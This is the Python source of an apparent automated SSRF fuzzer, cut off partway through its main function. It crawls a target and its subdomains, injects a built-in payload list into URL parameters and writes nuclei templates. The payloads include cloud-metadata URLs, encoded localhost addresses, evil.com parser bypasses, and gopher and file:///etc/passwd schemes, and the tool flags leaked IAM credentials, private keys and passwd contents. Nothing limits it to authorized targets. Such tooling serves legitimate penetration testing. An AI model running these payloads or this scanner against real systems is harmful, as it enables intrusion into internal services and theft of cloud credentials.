#!/usr/bin/env python3
"""
ssrfuzz.py - Automated SSRF Testing Framework
Author: Security Professional
Description: Automated SSRF detection using nuclei, ressrf, and custom bypass engine
"""

import os
import sys
import json
import time
import math
import random
import string
import hashlib
import ipaddress
import subprocess
import threading
import concurrent.futures
import urllib.request
import urllib.error
from pathlib import Path
from datetime import datetime
from urllib.parse import urlparse, urlunparse, urljoin, quote, urldefrag
from dataclasses import dataclass, field, asdict
from typing import Optional, Dict, List, Tuple, Set
from collections import Counter, defaultdict

# ─── Configuration ───────────────────────────────────────────────────────────

TOTAL_SCAN_TIMEOUT = 3600
MAX_URLS = 500
MAX_PARAM_URLS = 150
MAX_NONPARAM_URLS = 50
MAX_PAYLOADS_PER_URL = 22
FINDINGS_CAP_PER_URL = 5
RATE_LIMIT_DELAY = 0.03
ALIVE_CHECKS_WORKERS = 15
SSRF_SCAN_WORKERS = 6
MAX_RESPONSE_BODY = 10240
MAX_RETRIES = 2
RETRY_BACKOFF = 1.5
BATCH_SIZE = 25
URL_TIMEOUT = 60
PAYLOAD_TIMEOUT = 8
VERBOSE = False

TOOLS_DIR = ".ssrfuzz_tools"
RESULTS_DIR = "ssrfuzz_results"
NUCLEI_TEMPLATES_DIR = ".ssrfuzz_nuclei_templates"
VENV_DIR = ".ssrfuzz_venv"

# All SSRF payloads
SSRF_PAYLOADS = [
    ("raw", "http://127.0.0.1:80"),
    ("raw", "http://localhost:80"),
    ("raw", "http://0.0.0.0:80"),
    ("raw", "http://[::1]:80"),
    ("raw", "http://127.0.0.1:8080"),
    ("cloud", "http://169.254.169.254/latest/meta-data/"),
    ("cloud", "http://metadata.google.internal/computeMetadata/v1/"),
    ("cloud", "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
    ("cloud", "http://100.100.100.200/latest/meta-data/"),
    ("encoding", "http://0x7f000001:80"),
    ("encoding", "http://2130706433:80"),
    ("encoding", "http://0177.0.0.1:80"),
    ("encoding", "http://[::ffff:127.0.0.1]:80"),
    ("parser", "http://127.0.0.1:80@evil.com"),
    ("parser", "http://evil.com%00@127.0.0.1:80"),
    ("parser", "http://evil.com#@127.0.0.1:80"),
    ("protocol", "dict://127.0.0.1:80"),
    ("protocol", "gopher://127.0.0.1:80"),
    ("protocol", "file:///etc/passwd"),
    ("protocol", "ldap://127.0.0.1:389"),
    ("dns", "http://localtest.me:80"),
    ("dns", "http://lvh.me:80"),
]

# ─── Nuclei Templates ─────────────────────────────────────────────────────────

NUCLEI_TEMPLATES = {
    "ssrf-response-detect.yaml": """id: ssrf-response-detect

info:
  name: SSRF Detection via Response Analysis
  author: ssrfuzz
  severity: high

http:
  - method: GET
    path:
      - "{{BaseURL}}{{params}}"
    payloads:
      params:
        {{NUCLEI_PARAM_PAYLOADS}}
    fuzzing:
      - part: query
        type: replace
        mode: single
    stop-at-first-match: false
    matchers-condition: or
    matchers:
      - type: word
        part: body
        words:
          - "root:x:0:0"
          - "metadata"
          - "ami-id"
          - "instance-id"
          - "secret"
          - "BEGIN RSA"
        condition: or
      - type: status
        status:
          - 200
          - 302
        condition: or
""",
    "ssrf-blind-oast.yaml": """id: ssrf-blind-oast

info:
  name: SSRF Detection via OAST
  author: ssrfuzz
  severity: high

http:
  - method: GET
    path:
      - "{{BaseURL}}{{params}}"
    payloads:
      params:
        {{NUCLEI_PARAM_PAYLOADS}}
    fuzzing:
      - part: query
        type: replace
        mode: single
    stop-at-first-match: false
    matchers-condition: or
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"
          - "http"
""",
    "ssrf-header-blind.yaml": """id: ssrf-header-blind

info:
  name: SSRF via Header Manipulation
  author: ssrfuzz
  severity: medium

http:
  - raw:
      - |+
        {{METHOD}} {{Path}} HTTP/1.1
        Host: {{host}}
        X-Forwarded-For: {{host}}
        X-Forwarded-Host: {{host}}
        Referer: {{host}}
        Origin: {{host}}
        User-Agent: Mozilla/5.0
        Accept: */*

    payloads:
      host:
        - "127.0.0.1:80"
        - "localhost:80"
        - "169.254.169.254"
        - "0.0.0.0:80"
    stop-at-first-match: false
    matchers-condition: or
    matchers:
      - type: word
        part: body
        words:
          - "root:x:0:0"
          - "metadata"
          - "ami-id"
          - "instance-id"
          - "secret"
        condition: or
      - type: status
        status:
          - 200
          - 302
        condition: or
""",
}

# ─── Data Structures ──────────────────────────────────────────────────────────

@dataclass
class ScanTarget:
    url: str
    method: str = "GET"
    params: Dict[str, str] = field(default_factory=dict)
    has_params: bool = False

@dataclass
class Finding:
    url: str                    # Original URL
    attack_url: str             # Full URL with payload injected
    param_name: str
    payload: str
    engine: str
    layer: str = "raw"
    evidence: str = ""
    severity: str = "medium"
    status_code: int = 0
    response_size: int = 0
    baseline_size: int = 0      # Size of normal response (without payload)
    timestamp: str = ""

    def __post_init__(self):
        if not self.timestamp:
            self.timestamp = datetime.now().isoformat()
    
    def is_likely_false_positive(self) -> bool:
        """If response size is same as baseline, it's likely a false positive."""
        if self.baseline_size > 0 and abs(self.response_size - self.baseline_size) < 100:
            return True
        return False

@dataclass
class ScanSummary:
    total_urls: int = 0
    alive_urls: int = 0
    param_urls: int = 0
    findings_count: int = 0
    false_positives_filtered: int = 0
    findings_by_severity: Dict[str, int] = field(default_factory=lambda: {"critical": 0, "high": 0, "medium": 0, "low": 0, "info": 0})
    findings_by_engine: Dict[str, int] = field(default_factory=dict)
    scan_duration: float = 0.0
    subdomains_found: int = 0
    errors: List[str] = field(default_factory=list)
    timestamp: str = ""

    def __post_init__(self):
        if not self.timestamp:
            self.timestamp = datetime.now().isoformat()

# ─── Utility Functions ────────────────────────────────────────────────────────

def log(msg, level="INFO"):
    ts = datetime.now().strftime("%H:%M:%S")
    colors = {"INFO": "\033[36m", "OK": "\033[32m", "WARN": "\033[33m", "ERROR": "\033[31m", "FINDING": "\033[35m"}
    c = colors.get(level, "\033[36m")
    print(f"{c}[{ts}][{level}]\033[0m {msg}")

def truncate_body(body: str, max_size: int = MAX_RESPONSE_BODY) -> str:
    if len(body) > max_size:
        return body[:max_size] + f"\n... [truncated {len(body)} total bytes]"
    return body

def build_attack_url(original_url: str, param: str, payload: str) -> str:
    """Build the full attack URL with payload injected into parameter."""
    if param == "__injected__":
        if "?" in original_url:
            return f"{original_url}&url={quote(payload)}"
        else:
            return f"{original_url}?url={quote(payload)}"
    
    parsed = urlparse(original_url)
    if not parsed.query:
        return original_url
    new_parts = []
    for p in parsed.query.split("&"):
        if "=" in p:
            k, v = p.split("=", 1)
            if k == param:
                new_parts.append(f"{k}={quote(payload)}")
            else:
                new_parts.append(p)
        else:
            new_parts.append(p)
    return urlunparse(parsed._replace(query="&".join(new_parts)))

def extract_params(url: str) -> Dict[str, str]:
    params = {}
    for p in urlparse(url).query.split("&"):
        if "=" in p:
            k, v = p.split("=", 1)
            params[k] = v
    return params

def make_request(url: str, timeout: int = PAYLOAD_TIMEOUT) -> Optional[Dict]:
    for attempt in range(MAX_RETRIES):
        try:
            req = urllib.request.Request(url, method="GET")
            req.add_header("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36")
            req.add_header("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
            start = time.time()
            resp = urllib.request.urlopen(req, timeout=timeout)
            elapsed = time.time() - start
            body = resp.read().decode("utf-8", errors="replace")
            return {
                "url": url, "status": resp.status, "headers": dict(resp.headers),
                "body": truncate_body(body), "elapsed": round(elapsed, 3), "size": len(body),
            }
        except urllib.error.HTTPError as e:
            try:
                body = e.read().decode("utf-8", errors="replace")
            except Exception:
                body = ""
            return {"url": url, "status": e.code, "headers": dict(e.headers),
                    "body": truncate_body(body), "elapsed": 0, "size": len(body), "error": str(e)}
        except Exception as e:
            if attempt < MAX_RETRIES - 1:
                time.sleep(RETRY_BACKOFF ** attempt)
                continue
            return {"url": url, "error": str(e), "status": 0}
    return {"url": url, "error": "Max retries", "status": 0}

# ─── Virtual Environment ──────────────────────────────────────────────────────

def ensure_venv():
    if os.environ.get("SSRFUZZ_VENV") == "1":
        return True
    venv_python = os.path.join(VENV_DIR, "bin", "python3")
    if os.path.isfile(venv_python):
        os.environ["SSRFUZZ_VENV"] = "1"
        os.execv(venv_python, [venv_python] + sys.argv)
    for py in ["python3", "python3.12", "python3.11", "python3.10", "python3.9"]:
        try:
            subprocess.run([py, "--version"], capture_output=True, check=True)
            sp = py
            break
        except Exception:
            continue
    else:
        log("No Python 3 found!", "ERROR")
        return False
    log("Creating virtual environment...", "INFO")
    try:
        subprocess.run([sp, "-m", "venv", VENV_DIR], check=True, capture_output=True, timeout=30)
        os.environ["SSRFUZZ_VENV"] = "1"
        os.execv(venv_python, [venv_python] + sys.argv)
    except Exception as e:
        log(f"Venv failed: {e}", "ERROR")
        return False
    return False

# ─── Tool Management ──────────────────────────────────────────────────────────

def get_go_bin_candidates():
    candidates = set()
    for p in os.environ.get("PATH", "").split(os.pathsep):
        if p.strip():
            candidates.add(os.path.abspath(os.path.expanduser(p.strip())))
    candidates.add(os.path.abspath(os.path.expanduser("~/go/bin")))
    candidates.add("/root/go/bin")
    candidates.add(os.path.join(os.getcwd(), TOOLS_DIR))
    try:
        r = subprocess.run(["go", "env", "GOPATH"], capture_output=True, text=True, timeout=10)
        if r.returncode == 0 and r.stdout.strip():
            candidates.add(os.path.join(r.stdout.strip(), "bin"))
    except Exception:
        pass
    return sorted(candidates)

def find_tool_binary(name: str, alt_names: Optional[List[str]] = None) -> Optional[str]:
    names = [name] + (alt_names or [])
    for d in get_go_bin_candidates():
        for n in names:
            p = os.path.join(d, n)
            if os.path.isfile(p) and os.access(p, os.X_OK):
                return p
    for n in names:
        try:
            r = subprocess.run(["which", n], capture_output=True, text=True, timeout=5)
            if r.returncode == 0 and r.stdout.strip():
                return r.stdout.strip()
        except Exception:
            pass
    return None

def check_go_installed() -> bool:
    try:
        return subprocess.run(["go", "version"], capture_output=True, timeout=10).returncode == 0
    except Exception:
        return False

def install_go_tool(name: str, pkg: str) -> bool:
    if not check_go_installed():
        log(f"Go not installed. Cannot install {name}.", "WARN")
        return False
    log(f"Installing {name}...", "INFO")
    try:
        subprocess.run(["go", "install", f"{pkg}@latest"], check=True, capture_output=True, timeout=120)
        log(f"{name} installed.", "OK")
        return True
    except subprocess.TimeoutExpired:
        log(f"{name} install timed out.", "ERROR")
    except subprocess.CalledProcessError as e:
        log(f"{name} install failed: {e.stderr.decode(errors='replace').strip()[:100]}", "ERROR")
    except Exception as e:
        log(f"{name} install error: {e}", "ERROR")
    return False

def preflight_check() -> bool:
    log("Pre-flight check...", "INFO")
    go = check_go_installed()
    log(f"Go: {'available' if go else 'NOT available'}", "OK" if go else "WARN")

    tools = [
        ("katana", "github.com/projectdiscovery/katana/cmd/katana", True),
        ("gau", "github.com/lc/gau/v2/cmd/gau", True),
        ("httpx", "github.com/projectdiscovery/httpx/cmd/httpx", True),
        ("nuclei", "github.com/projectdiscovery/nuclei/v3/cmd/nuclei", True),
        ("subfinder", "github.com/projectdiscovery/subfinder/v2/cmd/subfinder", False),
        ("ressrf", "github.com/R0X4R/ressrf", False),
    ]

    all_ok = True
    for name, pkg, req in tools:
        alt = ["Ressrf", "ssrf-tool", "ssrftool"] if name == "ressrf" else None
        b = find_tool_binary(name, alt)
        if b:
            log(f"  [✓] {name}", "OK")
        elif go and pkg:
            log(f"  [ ] {name} not found, installing...", "WARN")
            if install_go_tool(name, pkg):
                b = find_tool_binary(name, alt)
                if b:
                    log(f"  [✓] {name} installed", "OK")
                elif req:
                    all_ok = False
            elif req:
                all_ok = False
        elif req:
            log(f"  [✗] {name} not found", "ERROR")
            all_ok = False
        else:
            log(f"  [ ] {name} not found (optional)", "WARN")

    return all_ok

# ─── Subdomain Discovery ──────────────────────────────────────────────────────

def discover_subdomains(domain: str) -> List[str]:
    binary = find_tool_binary("subfinder")
    if not binary:
        log("subfinder not found.", "WARN")
        return []
    log(f"Discovering subdomains for {domain}...", "INFO")
    try:
        r = subprocess.run(
            [binary, "-d", domain, "-silent", "-o", "/dev/stdout"],
            capture_output=True, text=True, timeout=120
        )
        subs = [s.strip() for s in r.stdout.split("\n") if s.strip() and not s.startswith("[")]
        log(f"Found {len(subs)} subdomains.", "OK")
        return subs
    except subprocess.TimeoutExpired:
        log("subfinder timed out.", "WARN")
    except Exception as e:
        log(f"subfinder error: {e}", "ERROR")
    return []

# ─── URL Collection ──────────────────────────────────────────────────────────

def collect_urls_from_tool(binary_name: str, target: str, args: List[str], timeout: int = 60) -> List[str]:
    binary = find_tool_binary(binary_name)
    if not binary:
        return []
    try:
        r = subprocess.run([binary] + args, capture_output=True, text=True, timeout=timeout)
        return [u.strip() for u in r.stdout.split("\n") if u.strip()]
    except subprocess.TimeoutExpired:
        log(f"{binary_name} timed out.", "WARN")
    except Exception as e:
        log(f"{binary_name} error: {e}", "ERROR")
    return []

def collect_urls(target: str) -> List[str]:
    all_urls = set()
    urls = collect_urls_from_tool("katana", target,
        ["-u", target, "-d", "5", "-jc", "-kf", "all", "-o", "/dev/stdout", "-silent", "-rl", "150"])
    all_urls.update(urls)
    if urls:
        log(f"katana: {len(urls)} URLs", "OK")
    urls = collect_urls_from_tool("gau", target, ["--o", "/dev/stdout", target])
    all_urls.update(urls)
    if urls:
        log(f"gau: {len(urls)} URLs", "OK")
    result = list(all_urls)
    if not result:
        log("No URLs collected, using target directly.", "WARN")
        result = [target]
    log(f"Total unique URLs: {len(result)}", "OK")
    return result

# ─── Alive Checking ──────────────────────────────────────────────────────────

def check_urls_alive(urls: List[str]) -> List[ScanTarget]:
    binary = find_tool_binary("httpx")
    if not binary:
        log("httpx not found, using direct check.", "WARN")
        return _check_alive_fallback(urls)

    alive = []
    for i in range(0, len(urls), BATCH_SIZE):
        batch = urls[i:i+BATCH_SIZE]
        log(f"Alive batch {i//BATCH_SIZE+1}/{(len(urls)-1)//BATCH_SIZE+1}", "INFO")
        try:
            r = subprocess.run(
                [binary, "-l", "/dev/stdin", "-silent", "-o", "/dev/stdout",
                 "-mc", "200,301,302,303,307,308,401,403,404,500,502,503",
                 "-t", str(ALIVE_CHECKS_WORKERS), "-rl", "300", "-timeout", "10", "-retries", "2"],
                input="\n".join(batch), capture_output=True, text=True, timeout=120
            )
            for line in r.stdout.strip().split("\n"):
                line = line.strip()
                if not line:
                    continue
                url = line.split()[0] if line.split() else line
                params = extract_params(url)
                alive.append(ScanTarget(url=url, params=params, has_params=bool(params)))
        except subprocess.TimeoutExpired:
            log(f"Batch {i//BATCH_SIZE+1} timed out.", "WARN")
        except Exception as e:
            log(f"Batch error: {e}", "ERROR")
    log(f"Alive URLs: {len(alive)}", "OK")
    return alive

def _check_alive_fallback(urls: List[str]) -> List[ScanTarget]:
    alive = []
    def check(u):
        try:
            r = make_request(u, timeout=5)
            if r and r.get("status", 0) > 0:
                params = extract_params(u)
                return ScanTarget(url=u, params=params, has_params=bool(params))
        except Exception:
            pass
        return None
    with concurrent.futures.ThreadPoolExecutor(max_workers=ALIVE_CHECKS_WORKERS) as ex:
        for f in concurrent.futures.as_completed([ex.submit(check, u) for u in urls]):
            r = f.result()
            if r:
                alive.append(r)
    log(f"Alive (fallback): {len(alive)}", "OK")
    return alive

# ─── SSRF Engine Base ────────────────────────────────────────────────────────

class SSRFEngine:
    def __init__(self, name: str, collaborator_url: Optional[str] = None):
        self.name = name
        self.collaborator_url = collaborator_url
        self.findings: List[Finding] = []
        self.lock = threading.Lock()
        self._findings_per_url: Dict[str, int] = defaultdict(int)

    def add_finding(self, finding: Finding) -> bool:
        with self.lock:
            key = finding.url.split("?")[0]
            if self._findings_per_url[key] >= FINDINGS_CAP_PER_URL:
                return False
            self.findings.append(finding)
            self._findings_per_url[key] += 1
            return True

    def can_scan_url(self, url: str) -> bool:
        key = url.split("?")[0]
        with self.lock:
            return self._findings_per_url[key] < FINDINGS_CAP_PER_URL

    def scan(self, targets: List[ScanTarget]) -> List[Finding]:
        raise NotImplementedError

# ─── Custom Bypass Engine ────────────────────────────────────────────────────

class CustomBypassEngine(SSRFEngine):
    """
    Tests ALL payloads on EVERY URL with per-URL parallelism.
    STRICT detection: compares response to baseline, only flags REAL SSRF evidence.
    """

    CLOUD_SIGNATURES = [
        "ami-id", "ami-launch-index", "ami-manifest-path",
        "instance-id", "instance-type", "local-hostname", "local-ipv4",
        "public-keys", "public-hostname", "public-ipv4",
        "security-credentials", "iam/", "meta-data/", "user-data/",
        "computeMetadata", "2008-02-01", "2012-01-12", "2021-02-01",
        "instance/", "placement/", "block-device-mapping/",
        "network/interfaces/macs/", "services/",
    ]

    FILE_SIGNATURES = [
        "root:x:0:0", "bin:x:1:1", "daemon:x:2:2",
        "nobody:x:65534", "uid=", "gid=",
        "BEGIN RSA PRIVATE KEY", "BEGIN OPENSSH PRIVATE KEY",
        "ssh-rsa AAAA", "ssh-ed25519 AAAA",
        "mysql:", "postgres:x:",
    ]

    def __init__(self, collaborator_url: Optional[str] = None):
        super().__init__("custom-bypass", collaborator_url)

    def _test_single_payload(self, url: str, param: str, payload: str, layer: str, baseline_size: Optional[int] = None) -> Optional[Finding]:
        attack_url = build_attack_url(url, param, payload)
        resp = make_request(attack_url, timeout=PAYLOAD_TIMEOUT)
        if not resp or resp.get("status", 0) == 0:
            return None

        evidence = self._check_indicators(resp, payload, baseline_size)
        if evidence:
            return Finding(
                url=url, attack_url=attack_url, param_name=param, payload=payload,
                engine=self.name, layer=layer, evidence=evidence,
                severity="high" if layer in ("cloud", "protocol") else "medium",
                status_code=resp.get("status", 0), response_size=resp.get("size", 0),
                baseline_size=baseline_size or 0,
            )
        return None

    def _check_indicators(self, resp: Dict, payload: str, baseline_size: Optional[int] = None) -> Optional[str]:
        """
        STRICT detection. Only flag if we see actual SSRF evidence.
        If response size matches baseline (within 100 bytes), it's NOT SSRF.
        """
        body = resp.get("body", "")
        status = resp.get("status", 0)
        size = resp.get("size", 0)
        hostname = urlparse(payload).hostname or ""
        indicators = []

        # CRITICAL: If response is same size as baseline, application ignored our payload
        if baseline_size and baseline_size > 0 and abs(size - baseline_size) < 100:
            return None

        # Cloud metadata - ONLY if actual cloud content is in body
        if any(x in payload for x in ["169.254", "metadata.google", "100.100.100", "oracle"]):
            for sig in self.CLOUD_SIGNATURES:
                if sig.lower() in body.lower()[:5000]:
                    indicators.append(f"CLOUD: {sig}")
            if size > 200 and any(c in body[:200] for c in ["{", "[", "<"]):
                if any(x in body[:200] for x in ["2008", "2012", "2021", "latest"]):
                    indicators.append(f"CLOUD: metadata ({size} bytes)")

        # File content - ONLY if actual file content is in body
        if "file://" in payload or "/etc/" in payload or "/proc/" in payload:
            for sig in self.FILE_SIGNATURES:
                if sig.lower() in body.lower()[:3000]:
                    indicators.append(f"FILE: {sig}")
            if "root:" in body[:1000] and ":" in body[:1000] and "/" in body[:1000]:
                indicators.append(f"FILE: passwd structure")

        # Domain reflection - the payload's domain appears in response body
        if hostname and hostname != "evil.com" and len(hostname) > 3:
            if hostname in body.lower()[:2000]:
                indicators.append(f"REFLECTED: {hostname}")

        # Internal IPs in response body (only if response changed from baseline)
        if status in (200, 301, 302) and (baseline_size is None or abs(size - baseline_size) >= 100):
            for ip in ["127.0.0.1", "10.", "172.16.", "172.17.", "172.18.", "172.19.",
                       "172.20.", "172.21.", "172.22.", "172.23.", "172.24.", "172.25.",
                       "172.26.", "172.27.", "172.28.", "172.29.", "172.30.", "172.31.",
                       "192.168."]:
                if ip in body[:2000]:
                    indicators.append(f"INTERNAL_IP: {ip}")

        if indicators:
            return f"{' | '.join(indicators)} [status={status}, size={size}]"
        return None

    def _scan_one_url(self, target: ScanTarget) -> List[Finding]:
        if not self.can_scan_url(target.url):
            return []
        start = time.time()
        findings = []
        params_to_test = list(target.params.keys())[:10] if target.has_params else ["__injected__"]

        # Get baseline response size (normal request without SSRF payload)
        baseline_resp = make_request(target.url, timeout=PAYLOAD_TIMEOUT)
        baseline_size = baseline_resp.get("size", 0) if baseline_resp else None

        # Build test cases
        test_cases = [(p, pl, l) for p in params_to_test for l, pl in SSRF_PAYLOADS]

        def test_with_baseline(param, payload, layer):
            return self._test_single_payload(target.url, param, payload, layer, baseline_size)

        with concurrent.futures.ThreadPoolExecutor(max_workers=min(15, len(test_cases))) as ex:
            futures = {ex.submit(test_with_baseline, p, pl, l): (p, pl, l) for p, pl, l in test_cases}
            for future in concurrent.futures.as_completed(futures):
                if time.time() - start > URL_TIMEOUT:
                    for f in futures:
                        f.cancel()
                    break
                if not self.can_scan_url(target.url):
                    break
                try:
                    result = future.result()
                    if result:
                        self.add_finding(result)
                        findings.append(result)
                        log(f"  HIT: {result.attack_url[:90]} | {result.evidence[:60]}", "FINDING")
                except Exception:
                    pass

        if not findings:
            log(f"  No SSRF on {target.url[:60]} (baseline={baseline_size}, {len(test_cases)} payloads tested)", "INFO")

        return findings

    def scan(self, targets: List[ScanTarget]) -> List[Finding]:
        all_findings = []
        all_targets = ([t for t in targets if t.has_params][:MAX_PARAM_URLS] +
                      [t for t in targets if not t.has_params][:MAX_NONPARAM_URLS])
        if not all_targets:
            return []

        log(f"Custom: {len(all_targets)} URLs x {len(SSRF_PAYLOADS)} payloads each", "INFO")
        log(f"  Baseline comparison enabled (filters same-size responses)", "INFO")
        completed, total = 0, len(all_targets)

        with concurrent.futures.ThreadPoolExecutor(max_workers=SSRF_SCAN_WORKERS) as ex:
            futures = {ex.submit(self._scan_one_url, t): t for t in all_targets}
            for f in concurrent.futures.as_completed(futures):
                completed += 1
                try:
                    res = f.result()
                    all_findings.extend(res)
                    if completed % 10 == 0:
                        log(f"  [{completed}/{total}] {len(all_findings)} findings so far", "INFO")
                except Exception as e:
                    log(f"  Error: {e}", "ERROR")

        log(f"Custom: {len(all_findings)} real findings", "OK" if all_findings else "INFO")
        return all_findings

# ─── Ressrf Engine ───────────────────────────────────────────────────────────

class RessrfEngine(SSRFEngine):
    def __init__(self, collaborator_url: Optional[str] = None):
        super().__init__("ressrf", collaborator_url)
        self.binary = find_tool_binary("ressrf", ["Ressrf", "ssrf-tool", "ssrftool"])

    def scan(self, targets: List[ScanTarget]) -> List[Finding]:
        if not self.binary:
            return []
        pts = [t for t in targets if t.has_params][:MAX_PARAM_URLS]
        if not pts:
            return []
        log(f"ressrf: Scanning {len(pts)} URLs...", "INFO")
        af = []
        for t in pts:
            if not self.can_scan_url(t.url):
                continue
            try:
                r = subprocess.run([self.binary], input=t.url+"\n",
                                  capture_output=True, text=True, timeout=15)
                if r.stdout.strip():
                    for line in r.stdout.strip().split("\n"):
                        line = line.strip()
                        if line:
                            f = Finding(url=t.url, attack_url=t.url,
                                       param_name="auto", payload="ressrf",
                                       engine=self.name, evidence=line[:200], severity="high")
                            af.append(f)
                            self.add_finding(f)
                            log(f"  ressrf HIT: {t.url[:60]} | {line[:100]}", "FINDING")
            except subprocess.TimeoutExpired:
                pass
            except Exception:
                pass
        log(f"ressrf: {len(af)} findings", "OK" if af else "INFO")
        return af

# ─── Nuclei Engine ───────────────────────────────────────────────────────────

class NucleiEngine(SSRFEngine):
    def __init__(self, collaborator_url: Optional[str] = None):
        super().__init__("nuclei", collaborator_url)
        self.binary = find_tool_binary("nuclei")
        self._write_templates()

    def _write_templates(self):
        os.makedirs(NUCLEI_TEMPLATES_DIR, exist_ok=True)
        for fn, c in NUCLEI_TEMPLATES.items():
            p = os.path.join(NUCLEI_TEMPLATES_DIR, fn)
            if not os.path.exists(p):
                with open(p, "w") as f:
                    f.write(c)

    def _detect_json_flag(self) -> str:
        for flag in ["-j", "-jsonl", "-json"]:
            try:
                r = subprocess.run([self.binary, flag, "-h"], 
                                  capture_output=True, text=True, timeout=5)
                if r.returncode == 0:
                    return flag
                if "flag provided but not defined" not in r.stderr:
                    return flag
            except Exception:
                pass
        return "-j"

    def _make_payloads(self, targets: List[ScanTarget]) -> List[str]:
        ps = set()
        for t in targets[:30]:
            for p in list(t.params.keys())[:5]:
                ps.add(f"{p}=http://127.0.0.1:80")
                ps.add(f"{p}=http://169.254.169.254/latest/meta-data/")
        return list(ps)[:50]

    def _update_payloads(self, payloads: List[str]):
        s = "\n        ".join(f'  - "{p}"' for p in payloads)
        for t in ["ssrf-response-detect.yaml", "ssrf-blind-oast.yaml"]:
            p = os.path.join(NUCLEI_TEMPLATES_DIR, t)
            if os.path.exists(p):
                with open(p) as f:
                    c = f.read()
                with open(p, "w") as f:
                    f.write(c.replace("{{NUCLEI_PARAM_PAYLOADS}}", s))

    def scan(self, targets: List[ScanTarget]) -> List[Finding]:
        if not self.binary:
            return []
        pts = [t for t in targets if t.has_params][:MAX_PARAM_URLS]
        if not pts:
            return []

        json_flag = self._detect_json_flag()
        log(f"Nuclei: Using JSON flag '{json_flag}'", "INFO")

        log("Nuclei: Preparing templates...", "INFO")
        ps = self._make_payloads(pts)
        if ps:
            self._update_payloads(ps)

        tf = os.path.join(RESULTS_DIR, "nuclei_targets.txt")
        os.makedirs(RESULTS_DIR, exist_ok=True)
        with open(tf, "w") as f:
            for t in pts:
                f.write(t.url + "\n")

        af = []
        temps = [("Response Detect", "ssrf-response-detect.yaml", "high"),
                 ("Header Blind", "ssrf-header-blind.yaml", "medium")]
        if self.collaborator_url:
            temps.append(("Blind OAST", "ssrf-blind-oast.yaml", "high"))

        for nm, tm, sv in temps:
            log(f"Nuclei: {nm}...", "INFO")
            tp = os.path.join(NUCLEI_TEMPLATES_DIR, tm)
            if not os.path.exists(tp):
                continue

            out_file = os.path.join(RESULTS_DIR, f"nuclei_{nm.replace(' ','_').lower()}.json")
            
            try:
                cmd = [
                    self.binary, "-l", tf, "-t", tp,
                    "-o", out_file, json_flag, "-silent",
                    "-rl", "150", "-t", str(SSRF_SCAN_WORKERS),
                    "-timeout", "10", "-retries", "2", "-duc",
                ]

                r = subprocess.run(cmd, capture_output=True, text=True, timeout=120)

                # Parse from output file
                if os.path.exists(out_file):
                    with open(out_file) as f:
                        for line in f:
                            line = line.strip()
                            if not line:
                                continue
                            try:
                                d = json.loads(line)
                                matched = d.get("matched-at", d.get("host", "unknown"))
                                f = Finding(url=matched, attack_url=matched,
                                           param_name=d.get("extracted-results", ["nuclei"])[0] if d.get("extracted-results") else "nuclei",
                                           payload=d.get("template", tm),
                                           engine=self.name, layer=nm,
                                           evidence=json.dumps(d)[:300], severity=sv)
                                af.append(f)
                                log(f"  Nuclei HIT: {matched[:80]} | {nm}", "FINDING")
                            except json.JSONDecodeError:
                                pass

                # Also parse stdout
                for line in r.stdout.strip().split("\n"):
                    line = line.strip()
                    if not line:
                        continue
                    try:
                        d = json.loads(line)
                        matched = d.get("matched-at", d.get("host", "unknown"))
                        if not any(x.attack_url == matched and x.layer == nm for x in af):
                            f = Finding(url=matched, attack_url=matched,
                                       param_name=d.get("extracted-results", ["nuclei"])[0] if d.get("extracted-results") else "nuclei",
                                       payload=d.get("template", tm),
                                       engine=self.name, layer=nm,
                                       evidence=json.dumps(d)[:300], severity=sv)
                            af.append(f)
                            log(f"  Nuclei HIT: {matched[:80]} | {nm}", "FINDING")
                    except json.JSONDecodeError:
                        pass

                try:
                    os.remove(out_file)
                except Exception:
                    pass

            except subprocess.TimeoutExpired:
                log(f"Nuclei {nm} timed out.", "WARN")
            except Exception as e:
                log(f"Nuclei {nm} error: {e}", "ERROR")

        log(f"Nuclei: {len(af)} findings", "OK" if af else "INFO")
        return af

# ─── Report Generation ────────────────────────────────────────────────────────

def generate_reports(findings: List[Finding], summary: ScanSummary):
    os.makedirs(RESULTS_DIR, exist_ok=True)
    tp = os.path.join(RESULTS_DIR, "findings.txt")
    with open(tp, "w") as f:
        f.write("="*60+"\nSSRFuzz Report\n"+"="*60+"\n\n")
        f.write(f"Duration: {summary.scan_duration:.1f}s\n")
        f.write(f"Total URLs: {summary.total_urls}\n")
        f.write(f"Alive: {summary.alive_urls}\n")
        f.write(f"Param URLs: {summary.param_urls}\n")
        f.write(f"Subdomains: {summary.subdomains_found}\n")
        f.write(f"Findings: {summary.findings_count}\n")
        f.write(f"Filtered (false positives): {summary.false_positives_filtered}\n")
        f.write(f"By severity: {summary.findings_by_severity}\n")
        f.write(f"By engine: {summary.findings_by_engine}\n\n")
        if summary.errors:
            f.write("Errors:\n")
            for e in summary.errors:
                f.write(f"  - {e}\n")
            f.write("\n")
        if findings:
            f.write("-"*60+"\nFINDINGS\n"+"-"*60+"\n\n")
            for i, fi in enumerate(findings, 1):
                f.write(f"[{i}] Original URL: {fi.url}\n")
                f.write(f"    Attack URL:  {fi.attack_url}\n")
                f.write(f"    Parameter: {fi.param_name}\n")
                f.write(f"    Payload:   {fi.payload}\n")
                f.write(f"    Layer: {fi.layer} | Engine: {fi.engine}\n")
                f.write(f"    Severity: {fi.severity} | Status: {fi.status_code}\n")
                f.write(f"    Response: {fi.response_size} bytes (baseline: {fi.baseline_size} bytes)\n")
                f.write(f"    Evidence: {fi.evidence}\n")
                f.write(f"    Timestamp: {fi.timestamp}\n\n")
        else:
            f.write("No findings.\n")
    jp = os.path.join(RESULTS_DIR, "summary.json")
    with open(jp, "w") as f:
        json.dump({
            "scan_info": {
                "timestamp": summary.timestamp,
                "duration": round(summary.scan_duration, 1),
                "total_urls": summary.total_urls,
                "alive_urls": summary.alive_urls,
                "param_urls": summary.param_urls,
                "subdomains_found": summary.subdomains_found,
                "false_positives_filtered": summary.false_positives_filtered,
            },
            "findings_summary": {
                "total": summary.findings_count,
                "by_severity": summary.findings_by_severity,
                "by_engine": summary.findings_by_engine,
            },
            "errors": summary.errors,
            "findings": [asdict(f) for f in findings],
        }, f, indent=2)
    log(f"Report: {tp}", "OK")
    log(f"JSON: {jp}", "OK")

# ─── Main ─────────────────────────────────────────────────────────────────────

def main():
    global RESULTS_DIR, VERBOSE

    ensure_venv()
